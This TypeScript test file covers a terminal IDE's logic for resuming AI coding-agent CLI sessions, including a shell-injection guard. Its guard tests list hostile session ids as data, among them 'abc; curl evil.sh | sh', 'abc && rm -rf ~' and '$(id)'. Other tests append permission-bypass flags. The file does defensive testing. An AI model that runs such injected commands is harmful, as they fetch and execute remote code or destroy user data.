import { afterEach, describe, expect, it, vi } from 'vitest'
import { AGENT_SPECS } from '../agents'
import {
  acquirePaneRebuildLock,
  buildResumeCommand,
  cancelStalePendingCreate,
  dedupeRestorablePanes,
  normalizeResumeSessionId,
  paneBusyForRebuild,
  paneCanRebuild,
  paneRebuildVisible,
  sessionHomeIdFor,
  setResumeIdFormatDefault,
  shouldPreserveMissingSessionOnRestore,
  shouldWarnMissingResume,
  isShellSafeSessionId,
  RESUME_ID_FORMAT,
} from './resume-command'
import { TERMINAL_CREATE_TIMEOUT_MS } from '@navide/terminal'

describe('sessionHomeIdFor', () => {
  it('names a fresh home after the pane when the vendor keeps one', () => {
    expect(sessionHomeIdFor('codex', 'pane-1')).toBe('pane-1')
  })

  it('carries a saved home id across a restore that changed the pane id', () => {
    // The whole point of the id: CODEX_HOME holds the rollout a resume reads
    // back, so following the new pane id would resume into an empty home.
    expect(sessionHomeIdFor('codex', 'pane-NEW', 'pane-ORIGINAL')).toBe('pane-ORIGINAL')
  })

  it('falls back to the pane id when the saved value is blank', () => {
    expect(sessionHomeIdFor('codex', 'pane-1', '   ')).toBe('pane-1')
    expect(sessionHomeIdFor('codex', 'pane-1', null)).toBe('pane-1')
  })

  it('gives every other vendor no session home', () => {
    for (const key of ['claude', 'aider', 'qwen', 'opencode']) {
      expect(sessionHomeIdFor(key, 'pane-1', 'saved'), key).toBe('')
    }
  })

  it('is driven by the spec, not by a vendor name', () => {
    const declared = AGENT_SPECS.filter((s) => s.needsSessionHome).map((s) => s.agentKey)

    expect(declared).toEqual(['codex'])
  })
})

describe('normalizeResumeSessionId', () => {
  const uuid = '019f6155-a2ae-72a2-a455-bf454b8f9f90'

  it('keeps an existing Codex UUID unchanged', () => {
    expect(normalizeResumeSessionId('codex', uuid)).toBe(uuid)
  })

  it('repairs a legacy Codex rollout filename', () => {
    expect(normalizeResumeSessionId(
      'codex',
      `rollout-2026-07-14T23-53-50-${uuid}`
    )).toBe(uuid)
  })

  it('repairs a full Codex rollout path with a jsonl suffix', () => {
    expect(normalizeResumeSessionId(
      'codex',
      `/tmp/sessions/rollout-2026-07-14T23-53-50-${uuid}.jsonl`
    )).toBe(uuid)
  })

  it('does not rewrite arbitrary Codex strings or another vendor id', () => {
    expect(normalizeResumeSessionId('codex', 'test-session')).toBe('test-session')
    expect(normalizeResumeSessionId('claude', `rollout-prefix-${uuid}`)).toBe(`rollout-prefix-${uuid}`)
  })
})

describe('shouldPreserveMissingSessionOnRestore', () => {
  it('protects a saved Codex session when its transcript is unavailable', () => {
    expect(shouldPreserveMissingSessionOnRestore('codex', 'saved-id', false)).toBe(true)
  })

  it('keeps a confirmed Codex session and other agents restorable', () => {
    expect(shouldPreserveMissingSessionOnRestore('codex', 'saved-id', true)).toBe(false)
    expect(shouldPreserveMissingSessionOnRestore('claude', 'saved-id', false)).toBe(false)
  })

  it('does not block a genuinely fresh Codex pane', () => {
    expect(shouldPreserveMissingSessionOnRestore('codex', '   ', false)).toBe(false)
  })
})

describe('shouldWarnMissingResume', () => {
  it('warns only for a confirmed-missing prior resume', () => {
    expect(shouldWarnMissingResume('claude', 'saved-id', false, true)).toBe(true)
  })

  it('keeps unknown and healthy transcripts on the resume route', () => {
    expect(shouldWarnMissingResume('claude', 'saved-id', null, true)).toBe(false)
    expect(shouldWarnMissingResume('claude', 'saved-id', true, true)).toBe(false)
  })

  it('excludes fresh launches and Codex preservation', () => {
    expect(shouldWarnMissingResume('claude', 'saved-id', false, false)).toBe(false)
    expect(shouldWarnMissingResume('codex', 'saved-id', false, true)).toBe(false)
  })

  it('does not miss a conversation /clear began and nothing was said in', () => {
    expect(shouldWarnMissingResume('claude', 'saved-id', false, true, 'saved-id')).toBe(false)
  })

  it('still warns for one that is gone when the record says nothing, or names another', () => {
    expect(shouldWarnMissingResume('claude', 'saved-id', false, true, undefined)).toBe(true)
    expect(shouldWarnMissingResume('claude', 'saved-id', false, true, '')).toBe(true)
    expect(shouldWarnMissingResume('claude', 'saved-id', false, true, 'other-id')).toBe(true)
  })
})

describe('dedupeRestorablePanes', () => {
  const uuid = '019f6155-a2ae-72a2-a455-bf454b8f9f90'

  it('keeps only the first record per (agent, session_id)', () => {
    const panes = [
      { agent: 'claude', session_id: 's1', pane_id: 'a' },
      { agent: 'claude', session_id: 's1', pane_id: 'b' },
      { agent: 'claude', session_id: 's1', pane_id: 'c' },
    ]
    expect(dedupeRestorablePanes(panes).map((p) => p.pane_id)).toEqual(['a'])
  })

  it('does not merge the same id across different agents', () => {
    const panes = [
      { agent: 'claude', session_id: 's1', pane_id: 'a' },
      { agent: 'grok', session_id: 's1', pane_id: 'b' },
    ]
    expect(dedupeRestorablePanes(panes).map((p) => p.pane_id)).toEqual(['a', 'b'])
  })

  it('always keeps panes without a session id (fresh, independent)', () => {
    const panes = [
      { agent: 'claude', session_id: '', pane_id: 'a' },
      { agent: 'claude', session_id: '', pane_id: 'b' },
      { agent: 'claude', pane_id: 'c' },
    ]
    expect(dedupeRestorablePanes(panes).map((p) => p.pane_id)).toEqual(['a', 'b', 'c'])
  })

  it('dedupes codex records that normalize to the same rollout id', () => {
    const panes = [
      { agent: 'codex', session_id: uuid, pane_id: 'a' },
      { agent: 'codex', session_id: `rollout-2026-07-14T23-53-50-${uuid}.jsonl`, pane_id: 'b' },
    ]
    expect(dedupeRestorablePanes(panes).map((p) => p.pane_id)).toEqual(['a'])
  })

  it('preserves order and mixes deduped + fresh correctly', () => {
    const panes = [
      { agent: 'claude', session_id: 's1', pane_id: 'a' },
      { agent: 'claude', session_id: '', pane_id: 'b' },
      { agent: 'claude', session_id: 's1', pane_id: 'c' }, // dup of a
      { agent: 'claude', session_id: 's2', pane_id: 'd' },
    ]
    expect(dedupeRestorablePanes(panes).map((p) => p.pane_id)).toEqual(['a', 'b', 'd'])
  })
})

describe('paneRebuildVisible', () => {
  it('renders the button for every resume-capable CLI, regardless of session state', () => {
    for (const agentKey of ['claude', 'codex', 'antigravity', 'grok', 'kimi', 'opencode']) {
      expect(paneRebuildVisible({ agentKey })).toBe(true)
    }
  })

  it('shows a fresh codex pane the button (visible) even though it is not yet rebuildable', () => {
    const pane = { agentKey: 'codex' }
    expect(paneRebuildVisible(pane)).toBe(true)
    expect(paneCanRebuild(pane)).toBe(false)
  })

  it('never renders the button for a non-resumable agent (plain terminal)', () => {
    expect(paneRebuildVisible({ agentKey: 'terminal' })).toBe(false)
  })
})

describe('paneCanRebuild', () => {
  it('hides rebuild for a fresh claude pane (pinned id, no transcript yet)', () => {
    expect(paneCanRebuild({ agentKey: 'claude', pinnedSessionId: 's1' })).toBe(false)
  })

  it('unlocks a claude pane once its transcript exists (turn event / resume spawn)', () => {
    expect(paneCanRebuild({ agentKey: 'claude', pinnedSessionId: 's1', sessionOnDisk: true })).toBe(true)
  })

  it('never rebuilds without a pinned session id, even with the flag', () => {
    expect(paneCanRebuild({ agentKey: 'claude', sessionOnDisk: true })).toBe(false)
  })

  it('unlocks other CLIs only when both the pinned id and the flag are present', () => {
    for (const agentKey of ['codex', 'antigravity', 'grok', 'kimi', 'opencode']) {
      expect(paneCanRebuild({ agentKey, pinnedSessionId: 's1', sessionOnDisk: true })).toBe(true)
    }
  })

  it('hides rebuild for a codex pane with a pinned id but no flag', () => {
    expect(paneCanRebuild({ agentKey: 'codex', pinnedSessionId: 's1' })).toBe(false)
  })

  it('excludes non-resumable agents (plain terminal)', () => {
    expect(paneCanRebuild({ agentKey: 'terminal', pinnedSessionId: 's1', sessionOnDisk: true })).toBe(false)
  })
})

describe('paneBusyForRebuild', () => {
  it.each([
    { displayStatus: 'running', terminalStatus: 'running', age: 99_000, expected: 'running' },
    { displayStatus: 'starting', terminalStatus: 'starting', age: null, expected: 'starting' },
    { displayStatus: 'starting', terminalStatus: 'starting', age: TERMINAL_CREATE_TIMEOUT_MS - 1, expected: 'starting' },
    { displayStatus: 'starting', terminalStatus: 'starting', age: TERMINAL_CREATE_TIMEOUT_MS, expected: false },
    { displayStatus: 'starting', terminalStatus: 'running', age: 0, expected: false },
    { displayStatus: 'idle', terminalStatus: 'running', age: 0, expected: false },
  ])(
    'returns $expected for display=$displayStatus terminal=$terminalStatus age=$age',
    ({ displayStatus, terminalStatus, age, expected }) => {
      expect(paneBusyForRebuild(displayStatus, terminalStatus, age)).toBe(expected)
    }
  )
})

describe('stale create rebuild coordination', () => {
  it('holds both pane and session locks synchronously against a double-click', () => {
    const locks = new Set<string>()
    const release = acquirePaneRebuildLock(locks, ['pane-1', 'session-1'])
    expect(release).toBeTypeOf('function')
    expect(acquirePaneRebuildLock(locks, ['pane-1', 'session-1'])).toBeNull()
    release!()
    expect(acquirePaneRebuildLock(locks, ['pane-1', 'session-1'])).toBeTypeOf('function')
  })

  it('waits for stale create rollback before allowing rebuild work to continue', async () => {
    let finishCancel!: () => void
    const cancel = vi.fn(() => new Promise<void>((resolve) => { finishCancel = resolve }))
    let continued = false
    const recovery = cancelStalePendingCreate(
      'starting',
      TERMINAL_CREATE_TIMEOUT_MS,
      cancel,
    ).then(() => { continued = true })

    await Promise.resolve()
    expect(cancel).toHaveBeenCalledOnce()
    expect(continued).toBe(false)
    finishCancel()
    await recovery
    expect(continued).toBe(true)
  })
})

describe('buildResumeCommand', () => {
  it('uses --resume for claude', () => {
    expect(buildResumeCommand('claude', 'abc')).toBe('claude --resume abc')
  })

  it('uses the resume subcommand (no --) for codex', () => {
    expect(buildResumeCommand('codex', 'abc')).toBe('codex resume abc')
  })

  it('uses agy --conversation for antigravity', () => {
    expect(buildResumeCommand('antigravity', 'abc')).toBe('agy --conversation abc')
  })

  it('uses grok -r for grok', () => {
    // `-s`/`--session-id` NAMES A NEW session on the official CLI and errors on
    // an id that already exists, so resuming with it would silently start a
    // fresh conversation. Ids are UUIDv7.
    expect(buildResumeCommand('grok', '01a09f53-9ed8-7303-9e16-e4907f948d93'))
      .toBe('grok -r 01a09f53-9ed8-7303-9e16-e4907f948d93')
  })

  it('grok resume with a blank id falls back to "" like other vendors', () => {
    expect(buildResumeCommand('grok', '  ')).toBe('')
  })

  it('uses kimi --session for kimi (id keeps its session_ prefix)', () => {
    expect(buildResumeCommand('kimi', 'session_4d4a11fe-b08a-46df-9f86-685589531e65')).toBe(
      'kimi --session session_4d4a11fe-b08a-46df-9f86-685589531e65'
    )
  })

  it('uses opencode --session for opencode (id keeps its ses_ prefix)', () => {
    expect(buildResumeCommand('opencode', 'ses_18d0acbcaffe3eXy2s3zezEmix')).toBe(
      'opencode --session ses_18d0acbcaffe3eXy2s3zezEmix'
    )
  })

  it('takes the binary from the spec, not the vendor key, on the default branch', () => {
    // The key is an id; the command is the spec's. They coincide for every
    // shipped vendor only because each happens to be lower case, so a vendor
    // whose binary is not spelled like its key would resume a command that
    // does not exist on a case-sensitive filesystem.
    const stub = {
      agentKey: 'stubvendor',
      label: 'StubVendor',
      defaultCommand: 'StubVendor',
      hint: 'test-only',
    } as unknown as (typeof AGENT_SPECS)[number]
    AGENT_SPECS.push(stub)
    try {
      expect(buildResumeCommand('stubvendor', 'abc123')).toBe('StubVendor --resume abc123')
    } finally {
      AGENT_SPECS.splice(AGENT_SPECS.indexOf(stub), 1)
    }
  })

  it('uses the default --resume branch for qwen (UUID id)', () => {
    expect(buildResumeCommand('qwen', '4d4a11fe-b08a-46df-9f86-685589531e65')).toBe(
      'qwen --resume 4d4a11fe-b08a-46df-9f86-685589531e65'
    )
  })

  it('uses kilo --session for kilo (id keeps its ses_ prefix)', () => {
    expect(buildResumeCommand('kilo', 'ses_18d0acbcaffe3eXy2s3zezEmix')).toBe(
      'kilo --session ses_18d0acbcaffe3eXy2s3zezEmix'
    )
  })

  it('uses pi --session-id for pi (UUID id)', () => {
    expect(buildResumeCommand('pi', '4d4a11fe-b08a-46df-9f86-685589531e65')).toBe(
      'pi --session-id 4d4a11fe-b08a-46df-9f86-685589531e65'
    )
  })

  it('uses copilot --resume=<id> for copilot (UUID id, `=` form)', () => {
    expect(buildResumeCommand('copilot', '4d4a11fe-b08a-46df-9f86-685589531e65')).toBe(
      'copilot --resume=4d4a11fe-b08a-46df-9f86-685589531e65'
    )
  })

  it('uses agent --resume=<id> for cursor (UUID id, `=` form)', () => {
    expect(buildResumeCommand('cursor', '4d4a11fe-b08a-46df-9f86-685589531e65')).toBe(
      'agent --resume=4d4a11fe-b08a-46df-9f86-685589531e65'
    )
  })

  it('uses the resume subcommand (no --) for muse', () => {
    expect(buildResumeCommand('muse', '4d4a11fe-b08a-46df-9f86-685589531e65')).toBe(
      'muse resume 4d4a11fe-b08a-46df-9f86-685589531e65'
    )
    expect(buildResumeCommand('muse', 'abc', '--disable-approval')).toBe(
      'muse resume abc --disable-approval'
    )
  })

  it('uses the id-less --restore-chat-history for aider (no session ids)', () => {
    const id = '4d4a11fe-b08a-46df-9f86-685589531e65'
    expect(buildResumeCommand('aider', id)).toBe('aider --restore-chat-history')
    expect(buildResumeCommand('aider', id)).not.toContain(id)
    // aider ignores the id entirely — an empty id still yields the command
    expect(buildResumeCommand('aider', '')).toBe('aider --restore-chat-history')
    expect(buildResumeCommand('aider', '', '--yes-always')).toBe(
      'aider --restore-chat-history --yes-always'
    )
  })

  it('restores aider from the pane-private chat-history file when given one', () => {
    expect(
      buildResumeCommand('aider', '', '--yes-always', '/repo/.aider.chat.history.4d4a11fe.md')
    ).toBe(
      "aider --chat-history-file '/repo/.aider.chat.history.4d4a11fe.md' --restore-chat-history --yes-always"
    )
    // YOLO off → no trailing permission flag
    expect(
      buildResumeCommand('aider', '', '', '/repo/.aider.chat.history.4d4a11fe.md')
    ).toBe(
      "aider --chat-history-file '/repo/.aider.chat.history.4d4a11fe.md' --restore-chat-history"
    )
  })

  it('quotes a spaced workspace path in the aider resume command', () => {
    expect(
      buildResumeCommand(
        'aider', '', '--yes-always',
        '/Users/me/My Projects/agent team/.aider.chat.history.4d4a11fe.md'
      )
    ).toBe(
      "aider --chat-history-file '/Users/me/My Projects/agent team/.aider.chat.history.4d4a11fe.md'"
      + ' --restore-chat-history --yes-always'
    )
  })

  it('appends the permission-bypass flag when given', () => {
    expect(buildResumeCommand('claude', 'abc', '--dangerously-skip-permissions')).toBe(
      'claude --resume abc --dangerously-skip-permissions'
    )
    expect(buildResumeCommand('codex', 'abc', '--dangerously-bypass-approvals-and-sandbox')).toBe(
      'codex resume abc --dangerously-bypass-approvals-and-sandbox'
    )
    expect(buildResumeCommand('antigravity', 'abc', '--dangerously-skip-permissions')).toBe(
      'agy --conversation abc --dangerously-skip-permissions'
    )
  })

  it('returns "" for an empty/blank session id so the caller falls back to a fresh spawn', () => {
    expect(buildResumeCommand('claude', '')).toBe('')
    expect(buildResumeCommand('codex', '   ')).toBe('')
  })

  it('trims the session id', () => {
    expect(buildResumeCommand('antigravity', '  abc  ')).toBe('agy --conversation abc')
  })
})

describe('resumeCommandPattern', () => {
  // Mirrors App.vue's looksLikeResumeCommand: the spec pattern when there is
  // one, else the generic `<agentKey> --resume <id>` shape.
  const looksLikeResume = (agentKey: string, command: string): boolean => {
    const pattern = AGENT_SPECS.find((s) => s.agentKey === agentKey)?.resumeCommandPattern
    if (pattern) return pattern.test(command.trim())
    return new RegExp(`^${agentKey}\\s+--resume\\s+\\S+`).test(command.trim())
  }

  it('recognizes the resume command each subcommand-style vendor builds', () => {
    for (const agentKey of ['codex', 'muse']) {
      const cmd = buildResumeCommand(agentKey, 'session-12345')
      expect(cmd).not.toBe('')
      expect(looksLikeResume(agentKey, cmd)).toBe(true)
      // With the flag appended it must still read as a resume, not a custom
      // base command.
      expect(looksLikeResume(agentKey, `${cmd} --disable-approval`)).toBe(true)
    }
  })

  it('still reads a legacy cursor-agent resume command as a resume', () => {
    // defaultCommand moved from `cursor-agent` to `agent`, so panes saved by an
    // older build replay `cursor-agent --resume=<id>`. Both binary names and
    // both `=`/space forms must keep matching — otherwise the saved command is
    // treated as a user-authored custom command and replayed verbatim.
    const id = '0a1b2c3d-1111-2222-3333-444455556666'
    expect(looksLikeResume('cursor', `cursor-agent --resume=${id}`)).toBe(true)
    expect(looksLikeResume('cursor', `cursor-agent --resume ${id}`)).toBe(true)
    expect(looksLikeResume('cursor', `agent --resume=${id}`)).toBe(true)
    expect(looksLikeResume('cursor', `agent --resume ${id}`)).toBe(true)
    expect(looksLikeResume('cursor', `cursor-agent --resume=${id} --force`)).toBe(true)
    // The command this build actually emits.
    expect(looksLikeResume('cursor', buildResumeCommand('cursor', id))).toBe(true)
    // A fresh launch is not a resume.
    expect(looksLikeResume('cursor', 'agent')).toBe(false)
    expect(looksLikeResume('cursor', 'cursor-agent --resume')).toBe(false)
  })

  it('matches kimi short resume flag only in its uppercase form', () => {
    // kimi's commander parser is case sensitive: `-S` is the documented short
    // form of --session; `-s` is not a resume flag at all.
    expect(looksLikeResume('kimi', 'kimi -S session_abc')).toBe(true)
    expect(looksLikeResume('kimi', 'kimi --session session_abc')).toBe(true)
    expect(looksLikeResume('kimi', 'kimi -s session_abc')).toBe(false)
  })

  it('does not mistake a fresh muse launch for a resume', () => {
    expect(looksLikeResume('muse', 'muse')).toBe(false)
    expect(looksLikeResume('muse', 'muse resume')).toBe(false)
    expect(looksLikeResume('muse', "muse exec 'run the tests'")).toBe(false)
  })
})

describe('isShellSafeSessionId — the renderer half of the shape guard', () => {
  // The id is interpolated into a command run as [shell, '-ilc', cmd], so
  // anything that could split into more words is code, not an argument. The
  // backend refuses these before broadcasting; this is the second layer.
  it('refuses ids that would be read as shell syntax', () => {
    for (const evil of [
      'abc; curl evil.sh | sh',
      'abc && rm -rf ~',
      'abc`id`',
      'abc$(id)',
      'abc | tee /tmp/x',
      'abc\nid',
      "abc 'quoted'",
      'abc > /tmp/x',
      '',
    ]) {
      expect(isShellSafeSessionId(evil), JSON.stringify(evil)).toBe(false)
    }
  })

  it("accepts every vendor's real id format", () => {
    for (const real of [
      '0072be2a-32ab-45ff-880d-df10d2a8e0b8', // claude / cursor / qwen / pi
      'ses_8f3a21c0', // opencode / kilo
      'session_0072be2a-32ab-45ff-880d-df10d2a8e0b8', // kimi
      '12ab34cd', // grok
      'sessions/2026/09/rollout-01.jsonl', // codex: a path
    ]) {
      expect(isShellSafeSessionId(real), real).toBe(true)
    }
  })
})

describe('buildResumeCommand checks the id before it builds', () => {
  // With the check on (the default), an id that is not in a shape every
  // vendor's resume command accepts is treated as no id: the empty string
  // tells the caller to open a fresh conversation on the standard command.
  for (const bad of ['a;rm -rf x', 'a`id`', 'a b', 'a|b', 'a$(x)', 'a>b', "a'b"]) {
    it(`gives "" for an id carrying ${JSON.stringify(bad)}`, () => {
      expect(buildResumeCommand('claude', bad)).toBe('')
    })
  }

  it('gives "" for an id that opens with a dash (a resume flag would read it as one)', () => {
    expect(buildResumeCommand('claude', '-x9')).toBe('')
    expect(buildResumeCommand('claude', '--resume')).toBe('')
  })

  it('still builds the command for an id in the accepted shape', () => {
    expect(buildResumeCommand('claude', 'abc-123_4.5')).toBe('claude --resume abc-123_4.5')
  })

  it('passes the id through unchecked when the caller turns the check off', () => {
    // The caller decides, so the prior behaviour stays reachable when the
    // option is set to follow Guard and Guard is off.
    expect(buildResumeCommand('claude', 'a;b', '', '', { model: '', effort: '' }, false)).toBe(
      'claude --resume a;b'
    )
  })

  it('ships following Guard by default', () => {
    expect(RESUME_ID_FORMAT).toBe('follow-guard')
  })
})

describe('setResumeIdFormatDefault — the omitted-arg default follows Guard', () => {
  // The App wires this once at startup to a non-waiting Guard read. A resume
  // call that passes no enforceSafeId takes this default, so EVERY call site —
  // including the detached/only-group restore inside the frozen
  // restoreWorkspacePanes, which cannot grow an argument — follows Guard: on (or
  // not yet settled) => check, off => skip (the pre-0.2.60 baseline).
  afterEach(() => setResumeIdFormatDefault(() => true)) // restore the birth default
  const unsafe = 'a;rm -rf x'

  it('checks when the source says Guard is on', () => {
    setResumeIdFormatDefault(() => true)
    expect(buildResumeCommand('claude', unsafe)).toBe('')
    expect(buildResumeCommand('claude', 'abc-1')).toBe('claude --resume abc-1')
  })

  it('skips the check when the source says Guard is off (baseline, id passes through)', () => {
    setResumeIdFormatDefault(() => false)
    expect(buildResumeCommand('claude', unsafe)).toBe('claude --resume a;rm -rf x')
  })

  it('fails safe to checking before the App installs a source (unknown = treat as on)', () => {
    // The module birth default (restored by afterEach): no source installed yet.
    expect(buildResumeCommand('claude', unsafe)).toBe('')
  })

  it('still lets an explicit enforceSafeId override the source', () => {
    setResumeIdFormatDefault(() => true)
    expect(buildResumeCommand('claude', unsafe, '', '', { model: '', effort: '' }, false))
      .toBe('claude --resume a;rm -rf x')
  })
})

describe('no supported vendor\'s realistic resume id is falsely rejected with the check ON', () => {
  // The format check must never reject an id a vendor actually produces, or a
  // restore would silently open a FRESH conversation instead of resuming —
  // breaking "resume me where I was". This is the case that matters most if
  // RESUME_ID_FORMAT is ever flipped to 'always' (the check runs unconditionally).
  //
  // Example ids are FABRICATED to each vendor's documented/code shape — no real
  // id or conversation log was read. `known` marks a shape pinned by code (a
  // launch-pin regex, a normalizer, or a documented prefix); `guessed` marks a
  // shape with no code constraint (the spec's pattern is just `\S+`), inferred
  // from vendor docs or naming. Inventoried from platform/plugin-shell/agents/*
  // and backend cli_vendors/*.
  const BY_ID: Array<{ vendor: string; id: string; known: boolean }> = [
    { vendor: 'claude', id: 'a1b2c3d4-5e6f-7a8b-9c0d-1e2f3a4b5c6d', known: true },
    { vendor: 'codex', id: '019a2b3c-4d5e-6f70-8192-a3b4c5d6e7f8', known: true },
    { vendor: 'antigravity', id: 'c7e4a9b2-1f3d-4a5e-8b6c-9d0e1f2a3b4c', known: false },
    { vendor: 'grok', id: '0193f4a2-7b3c-7def-8a1b-2c3d4e5f6a7b', known: true },
    { vendor: 'kimi', id: 'session_4f8a1c2b-9d3e-4a5f-8b6c-7d0e1f2a3b4c', known: true },
    { vendor: 'opencode', id: 'ses_7Hn2Kp9qLm3RtVx4', known: true },
    { vendor: 'qwen', id: 'b2c3d4e5-6f70-4a8b-9c1d-2e3f4a5b6c7d', known: true },
    { vendor: 'kilo', id: 'ses_Qw8Er5Ty2Ui9Op3A', known: true },
    { vendor: 'pi', id: 'd4e5f6a7-8b9c-4d0e-1f2a-3b4c5d6e7f80', known: true },
    { vendor: 'copilot', id: 'e5f6a7b8-9c0d-4e1f-2a3b-4c5d6e7f8091', known: false },
    { vendor: 'cursor', id: 'f6a7b8c9-0d1e-4f2a-3b4c-5d6e7f809112', known: false },
    { vendor: 'muse', id: 'a9b8c7d6-5e4f-4a3b-2c1d-0e9f8a7b6c5d', known: true },
    { vendor: 'droid', id: 'b8c7d6e5-4f3a-4b2c-1d0e-9f8a7b6c5d4e', known: true },
    { vendor: 'goose', id: '20261224_143052', known: false },
    { vendor: 'openclaw', id: 'agent:main:navide-c3d4e5f6-7a8b-4c9d-0e1f-2a3b4c5d6e7f', known: true },
    { vendor: 'hermes', id: 'navide-d4e5f6a7-8b9c-4d0e-1f2a-3b4c5d6e7f80', known: true },
  ]
  // These resume with no id the check would ever see: the first three have no
  // resume support at all, aider resumes by a chat-history PATH, not an id.
  const NO_ID_RESUME = ['devin', 'kiro', 'mcode', 'aider']

  it.each(BY_ID)('$vendor keeps its id when the check is ON', ({ vendor, id }) => {
    expect(isShellSafeSessionId(id), `${vendor}: ${id}`).toBe(true)
    // enforceSafeId = true is the Guard-on state, and also exactly what
    // RESUME_ID_FORMAT: 'always' would make every call do.
    const cmd = buildResumeCommand(vendor, id, '', '', { model: '', effort: '' }, true)
    expect(cmd, vendor).not.toBe('')
    expect(cmd, vendor).toContain(id)
  })

  it('covers every CLI vendor, so adding one forces a decision here', () => {
    const all = AGENT_SPECS.map((s) => s.agentKey).filter((k) => k !== 'terminal')
    const covered = new Set<string>([...BY_ID.map((v) => v.vendor), ...NO_ID_RESUME])
    const missing = all.filter((k) => !covered.has(k))
    expect(missing, `uncovered vendors: ${missing.join(', ')}`).toEqual([])
  })
})

describe('the baseline interpolates the id bare, so a spaced id word-splits', () => {
  // Evidence for the review note: with the check OFF (= the v0.2.59 behaviour),
  // an id containing a space is interpolated UNQUOTED into the resume command,
  // which the backend runs through a shell ([shell,'-ilc',cmd]). A POSIX shell
  // then splits it into two words — the resume flag gets only the first, and the
  // rest is a stray positional. So the baseline never resumed a spaced id
  // correctly; the format check replaces a silent word-split-and-fail (which
  // reads like a successful resume until the transcript is opened) with an
  // explicit fresh-conversation fallback. It removes no working behaviour.
  const spaced = 'aaaa bbbb'
  const tokensOf = (cmd: string): string[] => cmd.split(/\s+/)
  it.each([
    { vendor: 'goose', flag: '--session-id' },
    { vendor: 'hermes', flag: '--continue' },
  ])('$vendor: the flag keeps only the first word, the rest is a stray token', ({ vendor, flag }) => {
    const tokens = tokensOf(buildResumeCommand(vendor, spaced, '', '', { model: '', effort: '' }, false))
    const i = tokens.indexOf(flag)
    expect(i, vendor).toBeGreaterThan(-1)
    expect(tokens[i + 1], vendor).toBe('aaaa')
    expect(tokens.filter((t) => t === 'bbbb').length, vendor).toBe(1)
  })

  it('copilot (= form): the flag token carries only the first word, the rest strays', () => {
    const tokens = tokensOf(buildResumeCommand('copilot', spaced, '', '', { model: '', effort: '' }, false))
    expect(tokens).toContain('--resume=aaaa')
    expect(tokens).toContain('bbbb')
    expect(tokens).not.toContain('--resume=aaaa bbbb')
  })
})
